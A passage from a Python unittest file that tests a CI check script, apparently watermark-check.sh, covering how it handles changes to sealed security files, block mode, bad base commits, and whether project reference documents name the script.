        git(self.app, "commit", "-q", "-m", "fix")

    def test_a_sealed_security_change_passes_for_review_by_default(self):
        self.changed_security_file()
        r = self.ci()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("SECURITY REVIEW", r.stdout + r.stderr)

    def test_a_sealed_security_change_fails_when_set_to_block(self):
        self.changed_security_file()
        self.assertEqual(self.ci(CHANGED_SECURITY_FILES="block").returncode, 1)

    def test_a_bad_base_commit_is_a_setup_error_not_a_pass(self):
        self.sealed()
        self.assertEqual(self.ci(BASE_SHA="main").returncode, 2)

    def test_the_spec_and_the_standard_name_the_script(self):
        for rel in (".claude/make-it/references/watermark.md", ".claude/make-it/references/build-standards.md",
                    ".claude/commands/argo-it.md"):
            with open(os.path.join(ROOT, rel)) as f:
                text = f.read()
            if rel.endswith("/build-standards.md"):  # two files, read as one
                with open(os.path.join(ROOT, ".claude/make-it/references/build-standards-2.md")) as f:
                    text += f.read()
            self.assertTrue("scripts/watermark-check.sh" in text, rel)


if __name__ == "__main__":
    unittest.main(verbosity=1)
